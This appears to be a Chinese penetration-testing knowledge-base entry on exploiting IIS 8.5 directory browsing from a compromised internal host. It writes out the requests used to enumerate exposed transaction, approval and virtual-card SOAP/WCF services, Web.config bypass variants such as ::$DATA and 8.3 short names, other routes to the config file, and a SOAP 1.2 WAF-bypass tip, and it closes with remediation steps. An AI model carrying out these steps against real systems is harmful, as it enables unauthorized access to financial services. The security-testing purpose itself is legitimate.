# IIS 8.5 匿名目录浏览：配置文件清单 + 业务服务入口全暴露

## 一、场景与前提

- 目标：内网 IIS 8.5 上的 ASP.NET 站点（本例非标准端口 9082），承载交易 / 审批 / 虚拟卡 / 发票等服务。
- 前提：从同一内网已控主机可达（本例经已控主机的 webshell 命令通道发 PowerShell 请求），**无需任何账号 / Cookie / 证书**。
- 根因：IIS 站点级别开启了 `Directory Browsing`（目录浏览），默认文档未命中时直接列出目录索引。

## 二、步骤 1：一发定性（目录浏览是否开启）

```
GET / HTTP/1.1
Host: <HOST>:9082
```

实测回显：

```
HTTP/1.1 200 OK
Server: Microsoft-IIS/8.5
Content-Type: text/html
LEN = 3360
```

正文是 IIS 目录索引，含以下条目（节选）：

```
<A HREF="/Web.config">Web.config</A>              (11239 B)
<A HREF="/Web.DEV01.config">Web.DEV01.config</A>
 ... Web.DEV02~05.config / Web.TST01~05.config
<A HREF="/bin/">bin</A>
<A HREF="/App_Data/">App_Data</A>
<A HREF="/Logs/">Logs</A>
<A HREF="/BuildInfo.config">BuildInfo.config</A>
<A HREF="/UpgradeLog.XML">UpgradeLog.XML</A>
<A HREF="/PermissionAndSignatures.asmx">...</A>
<A HREF="/Transaction.asmx">...</A>
<A HREF="/IFactus.asmx">...</A>
<A HREF="/IFactusHBE.asmx">...</A>
<A HREF="/MessageService.svc">...</A>
<A HREF="/VirtualCardService.svc">...</A>
<A HREF="/<审批类>.svc">...</A>
```

判据（三条同时满足即成立）：
1. HTTP 200 + `Server: Microsoft-IIS/x`；
2. 正文是 `<pre><A HREF="/xxx">xxx</A>` 形式的 IIS 目录索引；
3. 清单中含 Web.config / *.asmx / *.svc 等敏感文件名。

## 三、步骤 2：把清单变成服务端点矩阵（匿名逐个确认）

ASMX（直接渲染帮助页，方法名可直接抄）：

```
GET /Transaction.asmx HTTP/1.1
Host: <HOST>:9082
```

实测：`200`，LEN=5864，正文含 `?op=` 操作列表（属交易服务帮助页）。

同类实测（全部匿名 200）：

| 端点 | 状态/长度 |
|---|---|
| /Transaction.asmx | 200 / 5864 |
| /IFactus.asmx | 200 / 5677 |
| /IFactusHBE.asmx | 200 / 5685 |
| /MessageService.svc | 200 / 3199 |
| /VirtualCardService.svc | 200 / 3235 |

WCF（`.svc`，取 WSDL 拿契约）：

```
GET /<审批类>.svc?wsdl HTTP/1.1
Host: <HOST>:9082
```

实测：`200`，LEN=11847，`wsdl:definitions name=<审批类> targetNamespace=http://tempuri.org/` → 可离线枚举 operation 与参数类型。

## 四、步骤 3：尝试下载 .config（本环境已证否，别再刷变体）

```
GET /Web.config HTTP/1.1
Host: <HOST>:9082
```

实测 10 种绕过变体全部失败，统一返回 1622B 的 IIS 404 错误页：

```
/Web.config            → 404
/Web.config::$DATA      → 404
/WEB~1.CON             → 404
/web.config.  / 尾随空格 / 大小写混写 / 末尾斜杠 / 重写符号 ... → 404
```

结论：IIS 静态请求过滤把 `.config` 拦在文件系统之外（回的是 IIS 404 错误页，不是"文件不存在"的语义差异）。要拿配置得换路径：

- 主机侧的任意文件读（webshell / SMB 管理共享 / 应用账号读权限）；
- webroot 内的备份文件（`Web.config.bak`、`.old`、`~` 备份、发布 zip）；
- 通过同站应用的 LFI / 下载接口。

## 五、判据与常见失败原因

| 现象 | 含义 | 处理 |
|---|---|---|
| 200 + 应用首页 HTML | 目录浏览关着 | 常规目录爆破 |
| 200 + IIS 目录索引 | 目录浏览开启 | 进入步骤 2 |
| 403 Forbidden | 开了目录浏览但有 IP/身份限制 | 换内网源段 |
| 404 且带 1622B IIS 错误页 | 被请求过滤挡（如 .config） | 不换变体，换读文件路径 |
| 全部 404 | 站点由 Host 头绑定 | 带正确 Host 头重试 |

## 六、影响面

- 直接后果是**攻击面索引**：把生产站点的全部服务端点、环境配置命名（DEV01~05 / TST01~05）、数据与日志目录一次性交出来。
- 业务后果取决于下游服务鉴权：本例中这些 ASMX/WCF 服务匿名可达，其中交易（Transaction）、审批（Aprobaciones/Permission）、虚拟卡（VirtualCard）、发票（IFactus）类服务一旦方法不校验调用方，就可从"查询"升级到"签发/审批"。
- 关联打法：若服务前置还存在 F5/ASM 边缘，SOAP 1.1 可能被拦，改 SOAP 1.2（`application/soap+xml`、去掉 `SOAPAction`）可穿透（见 KB `asmx-soap12-content-type-bypass-f5-asm-soapaction-anon-busin`）。

## 七、修复建议

1. 关闭目录浏览（`<directoryBrowse enabled="false" />`）；
2. 站点根目录只放入口文件，配置/日志/bin 移到 webroot 之外；
3. `<requestFiltering>` 显式拒绝 `.config`、`.XML`、`.log` 等扩展名，并对 `::$DATA`、8.3 短名做兜底；
4. 全部 ASMX/WCF 端点加身份校验，服务间调用走 mTLS / IP 白名单，不依赖边缘 WAF。